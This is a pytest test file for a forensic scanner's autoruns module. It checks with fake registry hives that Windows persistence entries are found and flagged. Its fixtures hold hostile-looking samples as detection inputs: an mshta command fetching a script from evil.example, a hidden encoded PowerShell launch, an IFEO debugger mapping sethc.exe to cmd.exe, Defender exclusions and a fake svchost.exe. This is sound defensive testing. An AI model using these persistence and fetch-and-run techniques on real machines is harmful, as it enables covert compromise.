"""Offline autoruns. Hives are faked with small objects shaped like regipy's
(get_key / iter_values / get_value / iter_subkeys), so these tests don't need
real hive files. tests on real hives run only if CGSCAN_TEST_VOLUME points at
an extracted volume tree (e.g. samples/vm107)."""
from __future__ import annotations
import os
from pathlib import Path

import pytest

from cgscan import autoruns as ar
from cgscan.core import Property, ScanResult, Verdict

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


# --- fake hive -------------------------------------------------------------

class V:
    def __init__(self, name, value):
        self.name, self.value = name, value


class K:
    def __init__(self, name, values=None, subkeys=None):
        self.name = name
        self.values = values or {}
        self.subkeys = subkeys or {}

        class H:
            last_modified = 133000000000000000
        self.header = H()

    def iter_values(self):
        return [V(n, v) for n, v in self.values.items()]

    def get_value(self, name):
        return self.values.get(name)

    def iter_subkeys(self):
        return list(self.subkeys.values())


class FakeHive:
    def __init__(self, tree: dict):
        self.root = self._build("", tree)

    def _build(self, name, d):
        vals = {k: v for k, v in d.items() if not isinstance(v, dict)}
        subs = {k: self._build(k, v) for k, v in d.items() if isinstance(v, dict)}
        return K(name, vals, subs)

    def get_key(self, path):
        k = self.root
        for part in [p for p in path.split("\\") if p]:
            match = {n.lower(): s for n, s in k.subkeys.items()}.get(part.lower())
            if match is None:
                raise KeyError(path)
            k = match
        return k


def nest(path: str, leaf: dict) -> dict:
    d = leaf
    for part in reversed(path.split("\\")):
        d = {part: d}
    return d


def merge(*ds):
    out: dict = {}
    for d in ds:
        for k, v in d.items():
            if isinstance(v, dict) and isinstance(out.get(k), dict):
                out[k] = merge(out[k], v)
            else:
                out[k] = v
    return out


@pytest.fixture
def vol(tmp_path):
    root = tmp_path / "win"
    for d in ["Users/logan/AppData/Roaming/Updater", "ProgramData/SysCache",
              "Windows/System32/Tasks", "Users/logan/Downloads",
              "ProgramData/Microsoft/Windows/Start Menu/Programs/StartUp",
              "Users/logan/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup"]:
        (root / d).mkdir(parents=True)
    (root / "Users/logan/AppData/Roaming/Updater/updater.exe").write_bytes(EICAR)
    (root / "ProgramData/SysCache/svchost.exe").write_bytes(EICAR)
    (root / "Windows/System32/userinit.exe").write_bytes(b"MZ")
    (root / "Windows/explorer.exe").write_bytes(b"MZ")
    (root / "Windows/System32/svchost.exe").write_bytes(b"MZ")
    return root


# --- command lines ---------------------------------------------------------

@pytest.mark.parametrize("cmd,image,args,flags", [
    (r'"C:\Users\logan\AppData\Roaming\Updater\updater.exe" /q',
     r"C:\Users\logan\AppData\Roaming\Updater\updater.exe", [], []),
    (r"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe -n vmusr",
     r"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe", [], []),
    (r"%SystemRoot%\system32\svchost.exe -k netsvcs -p", r"C:\Windows\system32\svchost.exe", [], []),
    (r"\SystemRoot\System32\drivers\acpi.sys", r"C:\Windows\System32\drivers\acpi.sys", [], []),
    (r"system32\DRIVERS\x.sys", r"C:\Windows\system32\DRIVERS\x.sys", [], []),
    (r"\??\C:\Windows\system32\drivers\y.sys", r"C:\Windows\system32\drivers\y.sys", [], []),
    (r"rundll32.exe C:\Users\logan\AppData\Local\a.dll,Start", "bare:rundll32.exe",
     [r"C:\Users\logan\AppData\Local\a.dll"], ["lolbin:rundll32.exe"]),
    (r"powershell -w hidden -enc SQBFAFgA", "bare:powershell.exe", [],
     ["lolbin:powershell.exe", "encoded_command"]),
    (r'cmd /c start "" "C:\ProgramData\SysCache\svchost.exe"', "bare:cmd.exe",
     [r"C:\ProgramData\SysCache\svchost.exe"], ["lolbin:cmd.exe"]),
    (r"mshta https://evil.example/x.hta", "bare:mshta.exe", [],
     ["lolbin:mshta.exe", "url_in_arguments"]),
    (r"%APPDATA%\x\y.exe", r"C:\Users\logan\AppData\Roaming\x\y.exe", [], []),
])
def test_command_targets(cmd, image, args, flags):
    targets, got_flags = ar.command_targets(cmd, ar.user_env("logan"))
    assert targets[0] == (image, "image")
    assert [t for t, role in targets if role == "argument"] == args
    assert got_flags == flags


def test_unexpanded_variable_gives_no_target():
    targets, flags = ar.command_targets(r"%FOO%\bar.exe", ar.base_env())
    assert targets == [] and flags == ["unexpanded_variable"]


def test_path_flags():
    assert ar.path_flags(r"C:\ProgramData\SysCache\svchost.exe") == ["system_name_wrong_dir", "user_writable_path"]
    assert "double_extension" in ar.path_flags(r"C:\Users\logan\Downloads\invoice.pdf.exe")
    assert ar.path_flags(r"C:\Windows\System32\svchost.exe") == []
    assert ar.path_flags(r"C:\Windows\explorer.exe") == []


# --- paths on the volume ---------------------------------------------------

def test_ci_path_is_case_insensitive_and_refuses_links(vol, tmp_path):
    assert ar.ci_path(vol, "users", "LOGAN", "appdata") == vol / "Users/logan/AppData"
    assert ar.ci_path(vol, "Users", "nobody") is None
    assert ar.ci_path(vol, "Users", "..", "..") is None
    (vol / "Users/escape").symlink_to(tmp_path)
    ar._listing.cache_clear()
    assert ar.ci_path(vol, "Users", "escape") is None
    assert ar.win_to_volume(vol, r"C:\PROGRAMDATA\syscache\SVCHOST.EXE") == vol / "ProgramData/SysCache/svchost.exe"
    assert ar.win_to_volume(vol, r"D:\ProgramData\SysCache\svchost.exe") is None


def test_bare_names_follow_search_order(vol):
    c = ar.Collector(vol)
    assert c.resolve_bare("explorer.exe") == r"C:\Windows\explorer.exe"
    assert c.resolve_bare("userinit.exe") == r"C:\Windows\System32\userinit.exe"
    assert c.resolve_bare("nope.exe") == r"C:\Windows\System32\nope.exe"


# --- collectors with fake hives ---------------------------------------------

def software_hive():
    return FakeHive(merge(
        nest(r"Microsoft\Windows\CurrentVersion\Run", {"Good": r'"C:\Windows\System32\svchost.exe"',
                                                         "Empty": ""}),
        nest(r"Microsoft\Windows NT\CurrentVersion\Winlogon",
             {"Shell": "explorer.exe", "Userinit": "C:\\Windows\\system32\\userinit.exe,"}),
        nest(r"Microsoft\Windows NT\CurrentVersion\Image File Execution Options",
             {"sethc.exe": {"Debugger": r"C:\Windows\System32\cmd.exe"}, "notepad.exe": {}}),
        nest(r"Microsoft\Windows Defender\Exclusions\Paths",
             {r"C:\ProgramData\SysCache": 0, r"C:\Users\logan\AppData\Roaming\Updater": 0}),
        nest(r"Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree",
             {"SysCacheUpdate": {"Id": "{1}", "SD": b"\x01"}, "Ghost": {"Id": "{2}"},
              "Microsoft": {"Windows": {"Stale": {"Id": "{3}", "SD": b"\x01"},
                                        "Fake": {"Id": "{4}", "SD": b"\x01"}}}}),
    ))


def test_software_collector(vol):
    c = ar.Collector(vol)
    c.software(software_hive())
    by_name = {e.name: e for e in c.rep.entries}
    assert "Empty" not in by_name
    assert by_name["Good"].flags == [] and by_name["Good"].targets[0].exists
    assert by_name["Shell"].flags == [], "default Winlogon shell is not flagged"
    assert by_name["Shell"].targets[0].win_path == r"C:\Windows\explorer.exe"
    assert by_name["Userinit"].flags == []
    assert by_name["Debugger"].flags[0] == "ifeo_debugger"
    assert len(c.rep.entries) == 4
    assert [x["value"] for x in c.rep.defender_exclusions] == [
        r"C:\ProgramData\SysCache", r"C:\Users\logan\AppData\Roaming\Updater"]


def test_nondefault_winlogon_flagged(vol):
    hive = FakeHive(nest(r"Microsoft\Windows NT\CurrentVersion\Winlogon",
                         {"Shell": r"explorer.exe, C:\ProgramData\SysCache\svchost.exe"}))
    c = ar.Collector(vol)
    c.software(hive)
    e = c.rep.entries[0]
    assert "nondefault_winlogon" in e.flags and e.noteworthy


def test_system_collector(vol):
    hive = FakeHive(merge(
        {"Select": {"Current": 2}},
        nest(r"ControlSet002\Control\Session Manager", {"BootExecute": ["autocheck autochk *"]}),
        nest(r"ControlSet002\Services", {
            "Good": {"Start": 2, "Type": 16, "ImagePath": r"%SystemRoot%\system32\svchost.exe -k x",
                     "Parameters": {"ServiceDll": r"%SystemRoot%\System32\good.dll"}},
            "Drv": {"Start": 0, "Type": 1, "ImagePath": r"\SystemRoot\System32\drivers\drv.sys"},
            "Manual": {"Start": 3, "Type": 16, "ImagePath": r"C:\x.exe"},
            "Bad": {"Start": 2, "Type": 16, "ImagePath": r"C:\ProgramData\SysCache\svchost.exe"},
        }),
        nest(r"ControlSet001\Services", {"Old": {"Start": 2, "Type": 16, "ImagePath": "C:\\old.exe"}}),
    ))
    c = ar.Collector(vol)
    c.system(hive)
    by_name = {e.name: e for e in c.rep.entries}
    assert set(by_name) == {"Good", "Drv", "Bad"}, "manual-start and non-current control sets skipped"
    assert by_name["Drv"].category == "driver"
    assert [t.role for t in by_name["Good"].targets] == ["image", "dll"]
    assert by_name["Bad"].noteworthy and "system_name_wrong_dir" in by_name["Bad"].flags
    assert by_name["Good"].detail["start"] == "auto"


def test_ntuser_collector(vol):
    hive = FakeHive(nest(r"Software\Microsoft\Windows\CurrentVersion\Run",
                         {"Updater": r"%APPDATA%\Updater\updater.exe"}))
    c = ar.Collector(vol)
    c.ntuser(hive, "logan")
    e = c.rep.entries[0]
    assert e.location == r"HKU\logan\Software\Microsoft\Windows\CurrentVersion\Run"
    assert e.user == "logan" and e.targets[0].exists
    assert e.targets[0].path == vol / "Users/logan/AppData/Roaming/Updater/updater.exe"


# --- tasks and startup -------------------------------------------------------

TASK = '''<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
  <Principals><Principal id="Author"><UserId>S-1-5-18</UserId></Principal></Principals>
  <Settings><Enabled>true</Enabled><Hidden>true</Hidden></Settings>
  <Actions Context="Author"><Exec><Command>C:\\ProgramData\\SysCache\\svchost.exe</Command>
  <Arguments>/q</Arguments></Exec></Actions>
</Task>'''


def test_tasks_parse_utf16_and_cross_check_taskcache(vol):
    tdir = vol / "Windows/System32/Tasks"
    (tdir / "SysCacheUpdate").write_bytes(b"\xff\xfe" + TASK.encode("utf-16-le"))
    (tdir / "Evil").write_bytes(b'<!DOCTYPE x [<!ENTITY a "aaaa">]><Task>&a;</Task>')
    c = ar.Collector(vol)
    c.tasks(software_hive())
    by_name = {e.name: e for e in c.rep.entries}
    t = by_name["SysCacheUpdate"]
    assert t.command == r"C:\ProgramData\SysCache\svchost.exe /q"
    assert t.detail["principal"] == "S-1-5-18" and t.detail["triggers"] == ["LogonTrigger"]
    assert {"task_hidden", "system_name_wrong_dir"} <= set(t.flags)
    assert by_name["Ghost"].flags == ["task_registry_only", "task_sd_missing"]
    assert by_name["Ghost"].noteworthy
    assert "task_sd_missing" not in t.flags
    assert any("DTDForbidden" in e for e in c.rep.errors), "DTDs in task XML are refused"


def _ms_task(cmd: str, hidden: bool = True) -> bytes:
    xml = TASK.replace(r"C:\ProgramData\SysCache\svchost.exe", cmd).replace(
        "<Hidden>true</Hidden>", f"<Hidden>{str(hidden).lower()}</Hidden>")
    return b"\xff\xfe" + xml.encode("utf-16-le")


def test_microsoft_task_noise_rules(vol):
    tdir = vol / "Windows/System32/Tasks/Microsoft/Windows"
    tdir.mkdir(parents=True)
    (tdir / "Fake").write_bytes(_ms_task(r"C:\Users\logan\AppData\Roaming\Updater\updater.exe"))
    (tdir / "Real").write_bytes(_ms_task(r"%windir%\system32\svchost.exe"))
    c = ar.Collector(vol)
    c.tasks(software_hive())
    by_name = {e.name: e for e in c.rep.entries}
    assert not by_name["Real"].noteworthy, "hidden Microsoft task running System32 is normal"
    assert not by_name["Stale"].noteworthy, "stale Microsoft TaskCache entry is normal"
    assert "microsoft_task_user_path" in by_name["Fake"].flags and by_name["Fake"].noteworthy


def test_replay_skips_empty_log_and_falls_back(tmp_path, monkeypatch):
    pytest.importorskip("regipy")
    import regipy.registry, regipy.recovery
    hive = tmp_path / "SOFTWARE"
    hive.write_bytes(b"x")
    (tmp_path / "SOFTWARE.LOG1").write_bytes(b"log")
    (tmp_path / "SOFTWARE.LOG2").write_bytes(b"")

    class H:
        def __init__(self, path):
            self.path = path
            dirty = path == str(hive)
            self.header = type("Hd", (), {"primary_sequence_num": 2 if dirty else 3,
                                          "secondary_sequence_num": 1 if dirty else 3})()
    calls = []

    def fake_apply(path, primary, secondary_log_path=None, restored_hive_path=None):
        calls.append((Path(primary).name, secondary_log_path))
        Path(restored_hive_path).write_bytes(b"r")
        return restored_hive_path, 1
    monkeypatch.setattr(regipy.registry, "RegistryHive", H)
    monkeypatch.setattr(regipy.recovery, "apply_transaction_logs", fake_apply)
    with ar.Hives() as hv:
        assert hv.open("SOFTWARE", hive).path != str(hive)
        assert hv.status["SOFTWARE"] == "replayed"
    assert calls == [("SOFTWARE.LOG1", None)], "empty LOG2 must not be passed in"


def test_startup_folder_scripts_flagged(vol):
    d = vol / "ProgramData/Microsoft/Windows/Start Menu/Programs/StartUp"
    (d / "desktop.ini").write_text("x")
    (d / "run.bat").write_text("echo")
    c = ar.Collector(vol)
    c.startup_folders(["logan"])
    assert [e.name for e in c.rep.entries] == ["run.bat"]
    assert c.rep.entries[0].flags[:1] == ["script_in_startup"]


# --- link + report -----------------------------------------------------------

def test_link_attaches_verdict_and_quarantine_id(vol):
    c = ar.Collector(vol)
    c.ntuser(FakeHive(nest(r"Software\Microsoft\Windows\CurrentVersion\Run",
                           {"Updater": r"%APPDATA%\Updater\updater.exe"})), "logan")
    exe = vol / "Users/logan/AppData/Roaming/Updater/updater.exe"
    r = ScanResult(path=exe)
    r.add(Property("yara:eicar", Verdict.MALWARE))
    ar.link(c.rep, [r], [{"id": "0003", "path": str(exe)}])
    e = c.rep.entries[0]
    assert e.verdict == "Malware" and e.quarantine_ids == ["0003"] and e.noteworthy
    d = c.rep.to_dict()
    assert d["summary"]["linked_to_flagged"] == 1
    assert c.rep.targets() == [exe]


def test_weak_flags_alone_are_not_noteworthy():
    e = ar.Entry("run_key", "HKU\\x", "OneDrive", "x", flags=["user_writable_path"])
    assert not e.noteworthy
    e.flags.append("target_missing")
    assert e.noteworthy, "launcher in a user folder pointing at a missing file"


def test_require_reports_missing(monkeypatch):
    import builtins
    real = builtins.__import__

    def fake(name, *a, **k):
        if name == "regipy":
            raise ImportError(name)
        return real(name, *a, **k)
    monkeypatch.setattr(builtins, "__import__", fake)
    with pytest.raises(RuntimeError, match="regipy"):
        ar.require()


# --- real hives (optional) ---------------------------------------------------

@pytest.mark.skipif(not os.environ.get("CGSCAN_TEST_VOLUME"), reason="set CGSCAN_TEST_VOLUME")
def test_real_volume_collects():
    pytest.importorskip("regipy")
    rep = ar.collect(Path(os.environ["CGSCAN_TEST_VOLUME"]))
    assert rep.hives.get("SOFTWARE") in ("clean", "replayed")
    assert rep.hives.get("SYSTEM") in ("clean", "replayed")
    assert rep.entries


def test_annotate_signatures_flags_unsigned_user_programs(vol):
    c = ar.Collector(vol)
    c.ntuser(FakeHive(nest(r"Software\Microsoft\Windows\CurrentVersion\Run",
                           {"Updater": r"%APPDATA%\Updater\updater.exe"})), "logan")
    exe = vol / "Users/logan/AppData/Roaming/Updater/updater.exe"
    e = c.rep.entries[0]
    assert not e.noteworthy
    calls = []

    def describe(p):
        calls.append(p)
        return {"status": "unsigned", "signer": "", "how": ""}

    ar.annotate_signatures(c.rep, describe)
    assert calls == [exe]
    assert "unsigned_target" in e.flags and e.noteworthy
    assert e.to_dict()["targets"][0]["signature"]["status"] == "unsigned"


def test_signed_or_system_targets_are_not_noteworthy():
    e = ar.Entry("run_key", "HKU\\x", "OneDrive", "x", flags=["user_writable_path"])
    t = ar.Target("C:\\Users\\x\\AppData\\Local\\OneDrive\\OneDrive.exe", Path("/nonexistent"), True)
    e.targets.append(t)
    rep = ar.AutorunsReport(entries=[e])
    ar.annotate_signatures(rep, lambda p: {"status": "microsoft", "signer": "Microsoft Corporation", "how": ""})
    assert "unsigned_target" not in e.flags and not e.noteworthy
    # unsigned but in a system folder: shown, not flagged as noteworthy
    e2 = ar.Entry("service", "HKLM\\x", "svc", "x", flags=[])
    e2.targets.append(ar.Target("C:\\Windows\\System32\\x.exe", Path("/nonexistent"), True))
    rep2 = ar.AutorunsReport(entries=[e2])
    ar.annotate_signatures(rep2, lambda p: {"status": "unsigned", "signer": "", "how": ""})
    assert "unsigned_target" in e2.flags and not e2.noteworthy
    # non-PE (describe returns None) and missing targets get nothing
    e3 = ar.Entry("startup", "x", "y", "z", flags=["user_writable_path"])
    e3.targets += [ar.Target("C:\\a.vbs", Path("/nonexistent"), True),
                   ar.Target("C:\\gone.exe", None, False)]
    ar.annotate_signatures(ar.AutorunsReport(entries=[e3]), lambda p: None)
    assert e3.targets[0].signature is None and not e3.noteworthy


@pytest.mark.parametrize("status,text", [
    ("microsoft", "signed by S"), ("other", "signed by S, not a trusted publisher"),
    ("unsigned", "unsigned"), ("mismatch", "signature by S doesn't match the file"),
    ("fake", "fake Microsoft signature (S)"), ("unverified", "signature could not be checked")])
def test_signature_label(status, text):
    assert ar.signature_label({"status": status, "signer": "S"}) == text
